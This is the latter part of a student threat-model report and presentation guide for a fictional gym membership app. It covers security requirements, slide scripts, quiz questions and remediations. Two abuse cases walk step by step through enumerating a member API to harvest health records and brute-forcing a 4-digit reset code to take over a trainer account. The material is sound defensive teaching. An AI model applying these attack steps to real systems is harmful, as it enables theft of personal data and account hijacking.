  - *Given* an authorized call is made to `GET /api/v1/members/3`,
  - *When* the JSON payload is returned,
  - *Then* the keys `"password"`, `"reset_otp"` must be absent, and phone numbers must be masked (e.g., `******1111`).

### Requirement R09: Centralized Security Event Audit Logging
- **Specification:** The application must maintain an append-only audit log recording security-relevant events: authentication failures, password resets, role changes, and health record updates. Logs must record timestamp (UTC), user ID, IP address, event type, and outcome.
- **ASVS 5.0 Mapping:** Chapter V7.1 (Log Content and Integrity Requirements), Requirement 7.1.1 & 7.1.2.
- **ISO 27001:2022 Mapping:** Control A.8.15 (Logging).
- **Testable Verification Criteria:**
  - *Given* an invalid login attempt or password reset is executed,
  - *When* the request completes,
  - *Then* an immutable log record is created containing the timestamp, client IP, targeted username, and event code without logging raw passwords.

### Requirement R10: Generic Error Handling & Information Leakage Prevention
- **Specification:** The application must catch all database and runtime exceptions globally. Responses must return generic, user-friendly messages without exposing database exception details, table names, or query strings.
- **ASVS 5.0 Mapping:** Chapter V7.4 (Error Handling), Requirement 7.4.1.
- **ISO 27001:2022 Mapping:** Control A.8.26 (Application Security Requirements).
- **Testable Verification Criteria:**
  - *Given* a malformed input triggers an internal database error,
  - *When* the HTTP response is returned to the user,
  - *Then* the HTTP status must be 500 with a message "An error occurred. Please contact support", and the response body must contain zero SQL syntax or query text.

---

## 6. 2 In-Depth Abuse Cases with Security Acceptance Criteria

### 6.1 Abuse Case 1: Unauthorized Harvest of Medical Notes via REST API IDOR
- **Abuse Case ID:** AC-01
- **Target Component:** Process P6 (`GET /api/v1/members/<id>`), Data Flow DF13/DF14/DF15.
- **Threat Actor:** Malicious Competitor Gym, Disgruntled Member, or External Attacker with a regular member account.
- **Actor Motivation:** Exfiltrate sensitive medical conditions, phone numbers, and training schedules of IronPeak members to poach clients, blackmail high-profile members, or report regulatory non-compliance under the DPDP Act 2023.

```
                    ABUSE CASE 1: ATTACK NARRATIVE
  [Attacker] (Logs in as Member 'rahul', user_id=3)
      │
      ├─► 1. Captures session cookie from browser
      │
      ├─► 2. Runs automated script: GET /api/v1/members/{1..2000}
      │
  [P6: Mobile API] (Lacks Object-Level Authorization Check)
      │
      ├─► 3. Executes: SELECT * FROM users WHERE id=?
      │
  [Data Exfiltration]
      └─► 4. Dumps: All 2,000 member records including:
             - Full Names & Phone Numbers
             - Password Hashes (MD5)
             - Medical Notes: "Mild asthma", "Knee ligament injury"
```

- **Step-by-Step Abuse Scenario:**
  1. The attacker registers a legitimate member account (`attacker_user`) or compromises low-privilege member credentials.
  2. The attacker observes that `/api/v1/members/<id>` requires login but does not check object ownership.
  3. The attacker writes a 5-line bash/python script iterating `<member_id>` from `1` to `2000`.
  4. The unhardened API serializes all database columns (`full_name`, `phone`, `goals`, `health_notes`, `password`, `reset_otp`).
  5. The attacker successfully compiles a comprehensive dossier of 2,000 gym members and their confidential health details.

- **Business & Legal Impact:**
  - Severe violation of India's **DPDP Act 2023** Section 8 (obligations of data fiduciaries to protect personal data).
  - Potential regulatory financial penalties of up to **₹250 Crore**.
  - Catastrophic loss of member trust and reputational collapse across Thane and Dombivli branches.

#### Security Acceptance Criteria (Gherkin Format)
```gherkin
Feature: Member API Object-Level Authorization and Data Minimization

  Scenario: Member attempts to access another member's confidential profile
    Given a user is authenticated with role "member" and ID 3
    When the user sends an HTTP GET request to "/api/v1/members/4"
    Then the response status code must be 403 Forbidden
    And the response body must not contain the target user's phone, health notes, or password hash

  Scenario: Trainer attempts to access an unassigned member's profile
    Given a user is authenticated with role "trainer" and ID 1 (Coach Vikas)
    When the user sends an HTTP GET request to "/api/v1/members/4" (assigned to Coach Anjali)
    Then the response status code must be 403 Forbidden
    And the response body must contain an authorization error message

  Scenario: Authorized member retrieves their own profile
    Given a user is authenticated with role "member" and ID 3
    When the user sends an HTTP GET request to "/api/v1/members/3"
    Then the response status code must be 200 OK
    And the JSON response must include "full_name", "plan", and "goals"
    And the JSON response must NOT include "password", "reset_otp", or unmasked "phone"
```

---

### 6.2 Abuse Case 2: Account Takeover via Predictable SMS OTP Brute Force
- **Abuse Case ID:** AC-02
- **Target Component:** Process P2 (`/forgot`, `POST /reset`), Data Flow DF03/DF05.
- **Threat Actor:** Rogue gym member or cybercriminal targeting high-value members or trainer accounts.
- **Actor Motivation:** Hijack personal trainer accounts to alter workout plans, cancel member bookings, vandalize profiles, or take over member accounts for extortion.

```
                    ABUSE CASE 2: ATTACK NARRATIVE
  [Attacker] (Targets username: "coach.vikas")
      │
      ├─► 1. Sends POST /forgot (username=coach.vikas)
      │      └─ Server generates 4-digit OTP: random.randint(1000, 9999)
      │
      ├─► 2. Launches automated multi-threaded brute force:
      │      POST /reset (username=coach.vikas, otp=1000..9999, new_password=Hacked@123)
      │
  [P2: Reset Service] (Lacks rate limiting, lockouts, or token expiry)
      │
      ├─► 3. Processes 9,000 combinations in ~20 seconds
      │      └─ Hit on OTP: password updated to Hacked@123
      │
  [Account Takeover]
      └─► 4. Attacker logs in as Coach Vikas with full trainer privileges!
```

- **Step-by-Step Abuse Scenario:**
  1. Attacker navigates to `/forgot` and enters target username `coach.vikas`.
  2. The server generates a non-cryptographic 4-digit code (`random.randint(1000, 9999)`), storing it in `users.reset_otp`.
  3. The attacker connects an automated tool (e.g., Python script or Burp Suite Intruder) targeting `POST /reset`.
  4. The tool cycles through the 9,000 possible 4-digit numbers.
  5. Because there is no rate limiting, no CAPTCHA, no IP throttle, and no attempt limit, the request finishes in seconds.
  6. The server accepts the matching OTP and overwrites the password with the attacker's chosen string.
  7. The attacker signs in as `coach.vikas`, achieving full vertical privilege escalation.

- **Business & Operational Impact:**
  - Full compromise of staff accounts and member schedules.
  - Potential malicious modification of workout routines for members with severe medical conditions (e.g., assigning heavy squats to a member with a torn knee ligament), creating direct physical liability.

#### Security Acceptance Criteria (Gherkin Format)
```gherkin
Feature: Password Reset OTP Cryptographic Strength and Anti-Brute Force Protection

  Scenario: Attacker attempts to brute force a password reset OTP
    Given a password reset request has been initiated for user "coach.vikas"
    And a secure 6-digit OTP has been generated
    When an attacker submits 3 consecutive incorrect OTP values to "/reset"
    Then the server must invalidate the reset token immediately
    And all subsequent submissions for that token must return HTTP 400 "Reset session revoked"
    And the account password must remain unchanged

  Scenario: Rate limiting on password reset initiation
    Given an IP address or username initiates a password reset request via "/forgot"
    When the client sends more than 5 reset requests within a 15-minute window
    Then the server must respond with HTTP 429 Too Many Requests
    And no additional SMS notifications or database updates must be dispatched
```

---

## 7. Presentation Deck Guide (8 Slides)

**Target Time:** 10–15 Minutes (12 min presentation + 3 min Q&A)  
**Rule:** Every team member speaks. Show the DFD live in draw.io / Threat Dragon. End with 2 interactive MCQs.

```
+----------------------------------------------------------------------------------------------------+
|                                    SLIDE ALLOCATION & TIMING GUIDE                                 |
+-------+----------------------------------------------------+------------------+--------------------+
| Slide | Slide Title & Focus                                | Suggested Speaker| Duration           |
+-------+----------------------------------------------------+------------------+--------------------+
| 1     | IronPeak Fitness Architecture & Threat Model Scope | Speaker 1        | 1.5 min            |
| 2     | Live Data Flow Diagram (DFD) & Trust Boundaries    | Speaker 2        | 2.5 min            |
| 3     | Systemic STRIDE Threat Analysis                    | Speaker 3        | 2.0 min            |
| 4     | Risk Rating Matrix & Top 5 Priority Threats        | Speaker 4        | 2.0 min            |
| 5     | Testable Security Requirements (ASVS & ISO 27001)  | Speaker 1        | 1.5 min            |
| 6     | Adversarial Abuse Cases (API IDOR & OTP Takeover)  | Speaker 2        | 1.5 min            |
| 7     | Remediation Roadmap & Architectural Hardening      | Speaker 3        | 1.0 min            |
| 8     | Interactive Class Quiz (2 MCQs) & Open Q&A         | Speaker 4 (All)  | 2.5 min            |
+-------+----------------------------------------------------+------------------+--------------------+
```

### Slide 1: Title & System Context (Speaker 1)
- **Visuals:** IronPeak Fitness logo / mockup; Gym location map (Thane & Dombivli); Summary statistics (2,000 members, 18 trainers).
- **Key Points:**
  - Application scope: Member portal, Trainer dashboard, Mobile JSON API, SMS OTP recovery.
  - High stakes: Managing sensitive personal data (health conditions/injuries) under India's **DPDP Act 2023**.
  - Objective: Proactive architectural threat modeling prior to implementation code review (Day 3).
- **Speaker Script:**
  > *"Good morning everyone. Today Group 6 presents the threat model for the IronPeak Fitness Member Application. IronPeak runs 3 premier fitness centers in Thane and Dombivli with over 2,000 members and 18 personal trainers. Our application handles sensitive personal data, including member medical conditions and phone numbers governed by the DPDP Act 2023. Today we will walk through our Data Flow Diagram, STRIDE threat catalog, priority risks, and formal security requirements."*

---

### Slide 2: Data Flow Diagram & Trust Boundaries (Speaker 2)
- **Visuals:** Live presentation of the DFD in **draw.io** or **OWASP Threat Dragon** (switch screen to tool!).
- **Key Points:**
  - 3 External Entities (Member, Trainer, SMS Gateway).
  - 6 Core Processes (P1: Auth, P2: Reset, P3: Member Portal, P4: Booking, P5: Trainer Dashboard, P6: Mobile API).
  - 2 Data Stores (SQLite `gym.db`, Client Session Cookie).
  - **4 Critical Trust Boundaries:**
    - TB1: Untrusted Public Client -> Web App Core.
    - TB2: Member vs. Trainer Role Privilege Boundary.
    - TB3: App Server -> SQLite Database.
    - TB4: Server -> Third-Party SMS Provider.
- **Speaker Script:**
  > *"Here is our application's Level-1 Data Flow Diagram live in draw.io. Notice our four distinct trust boundaries. The most critical is Trust Boundary 2 between members and trainers. Looking at Process 6, our mobile API endpoint queries the database directly and crosses Trust Boundary 1 without checking object ownership—a critical architectural flaw we will explore."*

---

### Slide 3: Threat Landscape & STRIDE Analysis (Speaker 3)
- **Visuals:** STRIDE hexagon graphic with all 6 categories represented; Highlighted threat cards for S-T-R-I-D-E.
- **Key Points:**
  - 16 total threats identified across every STRIDE category.
  - **Spoofing (S):** SQL injection login bypass, weak session cookie forging (`secret_key="ironpeak"`).
  - **Tampering (T):** BOLA in workout plans, CSRF on goal submissions.
  - **Repudiation (R):** Zero audit logging on medical notes modifications and session bookings.
  - **Information Disclosure (I):** API IDOR leaking full database rows, hardcoded SMS keys, XSS via `|safe`.
  - **Denial of Service (D):** SMS credit exhaustion via unthrottled reset endpoint.
  - **Elevation of Privilege (E):** Horizontal and vertical role escalation via cookie tampering.
- **Speaker Script:**
  > *"When applying the STRIDE methodology, we uncovered threats across all six categories. Notice that our design suffered from compounding vulnerabilities: weak authentication allowed spoofing, unvalidated endpoints allowed tampering, and missing audit trails left our system vulnerable to non-repudiation disputes."*

---

### Slide 4: Risk Evaluation & Top 5 Priority Threats (Speaker 4)
- **Visuals:** 4x4 Risk Matrix heat map showing distribution of 16 threats; Prominent Callout of the Top 5.
- **Key Points:**
  - Scoring: Likelihood (1–4) × Impact (1–4).
  - **Top 5 Priority Threats:**
    1. **T01 (SQLi Login Bypass):** Score 16 | Strategy: **ELIMINATE** (Parameterized queries).
    2. **T09 (API IDOR Health Leak):** Score 16 | Strategy: **MITIGATE** (ABAC + DTO filtering).
    3. **T03 (4-Digit OTP Brute Force):** Score 16 | Strategy: **MITIGATE** (6-digit crypto OTP + lockouts).
    4. **T12 (Stored XSS via `|safe`):** Score 12 | Strategy: **ELIMINATE** (Remove filter + CSP).
    5. **T10/T02 (Hardcoded Secrets & MD5):** Score 12 | Strategy: **ELIMINATE** (Env vars + Argon2id).
- **Speaker Script:**
  > *"By plotting our threats on a 4x4 Likelihood-Impact matrix, three threats immediately hit our maximum risk score of 16: SQL Injection, API IDOR, and OTP Brute Force. For our top 5, we have committed to either eliminating the vulnerability entirely through architectural refactoring or mitigating it with defense-in-depth controls."*

---

### Slide 5: Security Architecture Requirements (Speaker 1)
- **Visuals:** Comparative mapping table linking Requirements to OWASP ASVS 5.0 and ISO/IEC 27001:2022.
- **Key Points:**
  - 10 specific, testable requirements covering input validation, cryptography, session management, and privacy.
  - Highlight R01 (ASVS V5.3 / ISO A.8.25 - Parameterized Queries).
  - Highlight R02 (ASVS V4.1 / ISO A.8.2 - Object-Level Access Control).
  - Highlight R08 (ASVS V8.3 / ISO A.8.11 - DPDP Act Data Minimization).
- **Speaker Script:**
  > *"Rather than relying on vague security goals, we wrote 10 specific, testable security requirements directly mapped to OWASP ASVS 5.0 and ISO 27001 Annex A. For instance, Requirement 2 mandates strict object-level access control on the mobile API, ensuring members cannot view peers' medical notes."*

---

### Slide 6: Adversarial Abuse Cases (Speaker 2)
- **Visuals:** Attack tree / Sequence diagram illustrating Abuse Case 1 (API IDOR) and Abuse Case 2 (OTP Takeover).
- **Key Points:**
  - **Abuse Case 1 (Medical Data Exfiltration):**
    - Exploit: Iterating `GET /api/v1/members/<id>` from 1 to 2000.
    - Impact: Massive DPDP Act 2023 violation (up to ₹250 Crore penalty).
    - Acceptance Criteria: Tested via Gherkin scenarios with strict 403 Forbidden enforcement.
  - **Abuse Case 2 (Account Takeover via OTP Brute Force):**
    - Exploit: Automated cycling of 9,000 4-digit OTP combinations in 20 seconds.
    - Acceptance Criteria: Cryptographic 6-digit OTP, 3-attempt token revocation, and rate limiting.
- **Speaker Script:**
  > *"To validate our architecture against adversarial behavior, we developed two complete abuse cases. In Abuse Case 1, an attacker simply iterates member IDs through the API to dump all medical notes. Our Gherkin acceptance criteria provide our engineering team with explicit unit and integration tests to verify remediation."*

---

### Slide 7: Architectural Remediation Roadmap (Speaker 3)
- **Visuals:** "Before vs. After" architecture diagram; Code snippet side-by-side comparison.
- **Key Points:**
  - Day 3 preparation: Replacing inline SQL with parameterized queries.
  - Deprecating MD5 in favor of Argon2id.
  - Removing Jinja2 `|safe` filter across all templates.
  - Enforcing environment variables for all secrets (`.env`).
  - Implementing an immutable `audit_logs` table in SQLite.
- **Speaker Script:**
  > *"Our threat model directly sets the stage for Day 3 code review and refactoring. By transitioning from concatenated SQL to parameterized queries, eliminating dangerous template filters, and securing secret keys in environment variables, IronPeak Fitness will achieve compliance and enterprise-grade resilience."*

---

### Slide 8: Interactive Audience Quiz & Open Q&A (Speaker 4 & All)
- **Visuals:** Display MCQs on screen with ABCD options; Interactive polling of the class.
- **Key Points:**
  - Run the 2 Multiple Choice Questions with the audience.
  - Reveal answers with technical explanations.
  - Open floor for instructor and peer Q&A (3 minutes).
- **Speaker Script:**
  > *"To test everyone's understanding of our threat model, we will now conclude with two quick questions for the class. Let's see who can spot the primary vulnerability in our mobile API!"*

---

## 8. Audience Interactive MCQs

### Question 1: API Vulnerability & Privacy Compliance
**Question:**  
In the IronPeak Fitness application, an authenticated member (`rahul`) can issue an HTTP GET request to `/api/v1/members/4` and retrieve the complete profile of another member (`sneha`), including her private injury notes and phone number. Under the OWASP Top 10 API Security standard and the DPDP Act 2023, what is the classification of this vulnerability and its primary regulatory risk?

- **A)** Broken Function Level Authorization (BFLA); risk of distributed denial of service against the database.
- **B)** Broken Object Level Authorization (BOLA / IDOR); risk of catastrophic sensitive personal data leakage under the DPDP Act 2023 with penalties up to ₹250 Crore.
- **C)** Server-Side Request Forgery (SSRF); risk of unauthorized external cloud service querying.
- **D)** Insecure Deserialization; risk of arbitrary remote code execution on the Flask web server.

#### Answer & Explanation:
- **Correct Answer:** **B**
- **Explanation:**
  - **Why B is correct:** The endpoint `/api/v1/members/<member_id>` verifies that a user is logged in, but fails to verify whether that user has authorization to access the specific object requested (`member_id=4`). This is textbook **Broken Object Level Authorization (BOLA)**, also known as Insecure Direct Object Reference (IDOR). Because health notes (injuries, conditions) and contact info constitute Sensitive Personal Data under India's **DPDP Act 2023**, exposing them carries penalties of up to **₹250 Crore** for failing to implement reasonable security safeguards.
  - **Why A is incorrect:** Broken Function Level Authorization (BFLA) refers to accessing administrative or privileged functions (e.g., a member invoking a trainer-only endpoint). Here the function is valid for members, but the object accessed belongs to another user.
  - **Why C is incorrect:** Server-Side Request Forgery (SSRF) occurs when the backend server is induced to make an unauthorized outbound request to an internal or external resource. No outbound requests are initiated here.
  - **Why D is incorrect:** Insecure Deserialization involves untrusted byte streams being instantiated into objects in memory; here standard JSON serialization of database rows is used.

---

### Question 2: Password Reset Mechanism Security
**Question:**  
The IronPeak password reset mechanism generates a 4-digit OTP using Python's `random.randint(1000, 9999)` and accepts submissions via `POST /reset` without attempt limits or expiration checks. Which combination of architectural controls is required to properly secure this mechanism against account takeover?

- **A)** Increase the OTP to 16 digits and send it using standard HTTP GET query parameters.
- **B)** Keep the 4-digit OTP but encrypt the SQLite database file using BitLocker.
- **C)** Generate a cryptographically secure 6-digit OTP using `secrets`, store its salted hash with a 10-minute expiry, revoke the token after 3 failed attempts, and enforce IP/username rate limiting.
- **D)** Restrict the `/reset` route to only accept requests originating from internal localhost IP addresses.

#### Answer & Explanation:
- **Correct Answer:** **C**
- **Explanation:**
  - **Why C is correct:** A robust OTP implementation requires multi-layered defense: (1) using a cryptographically secure pseudo-random number generator (`secrets` instead of pseudo-random `random` which is predictable via Mersenne Twister state recovery), (2) expanding entropy to at least 6 digits (1,000,000 possibilities), (3) storing the OTP as a salted hash so a database dump does not disclose active reset codes, (4) applying a strict expiration window (e.g., 10 minutes), (5) immediately invalidating the token after 3 consecutive failed attempts to eliminate brute force attacks, and (6) enforcing rate limiting on the endpoint.
  - **Why A is incorrect:** A 16-digit OTP is impractical for SMS delivery, and transmitting reset tokens via GET query parameters exposes them in server access logs, browser history, and HTTP Referer headers.
  - **Why B is incorrect:** Database encryption at rest does not protect against online brute-force attacks targeting an active web service endpoint.
  - **Why D is incorrect:** Real-world gym members access password reset from mobile phones and home networks over the internet; restricting `/reset` to localhost breaks legitimate business functionality.

---

## 9. Code & Template Security Hardening: Breach Scenarios & Verified Fixes

All threat modeling requirements from Section 4 and Section 5 have been implemented into the codebase (`app.py`) and HTML templates (`templates/*.html`).

For the complete, line-by-line breach analysis, proof-of-concept exploits, and automated test suite, see:  
👉 **[BREACH_SCENARIOS_AND_FIXES.md](file:///Users/jeevan/Desktop/ironpeak-gym/BREACH_SCENARIOS_AND_FIXES.md)**

### Quick Reference of Implemented Remediations:
1. **Templates Folder (`templates/`) Hardening:**
   - **`templates/base.html`:** Modernized UI tokens, role-based visual badges, and defense-in-depth CSP security headers.
   - **`templates/login.html`:** Added `<input type="hidden" name="csrf_token" value="{{ csrf_token() }}">`, autocomplete attributes, and secure form layout.
   - **`templates/register.html`:** Added CSRF token, 8-character password constraint, and 10-digit phone regex validation.
   - **`templates/forgot.html`:** Added CSRF tokens on both `/forgot` and `/reset` forms, 6-digit OTP formatting, and generic status notices.
   - **`templates/member.html`:** Added CSRF tokens on `/goals` and `/book` forms, confidential health note styling, and booking schedule validation.
   - **`templates/trainer.html`:** **REMOVED `|safe` filter** from `{{ m.goals }}` to eliminate Stored XSS; added CSRF tokens to plan update forms; added DPDP Act 2023 confidential medical badges.
   - **`templates/error.html`:** Replaced verbose stack trace leakage with generic, safe user notifications.

2. **Backend Application (`app.py`) Hardening:**
   - **SQL Injection Eliminated:** Parameterized queries (`SELECT ... WHERE username = ?`) replace vulnerable string concatenation.
   - **BOLA / IDOR Eliminated:** `/api/v1/members/<id>` enforces object-level access control; `/trainer/plan` checks trainer-member assignment.
   - **Password Security Hardened:** Replaced MD5 with modern salted Werkzeug hashes (`scrypt`/`pbkdf2`) with automatic migration.
   - **OTP Lifecycle Hardened:** 6-digit cryptographic OTP (`secrets.randbelow`), SHA-256 hashed, 10-minute expiry, 3-attempt lockout.
   - **CSRF Defense:** Session synchronizer token validated via `@app.before_request`.
   - **Audit Logging:** SQLite `audit_logs` table records all authentication events, BOLA attempts, and data updates.

---
*Report & Presentation Guide prepared for Group 6 – ITM Secure Application Development Course.*

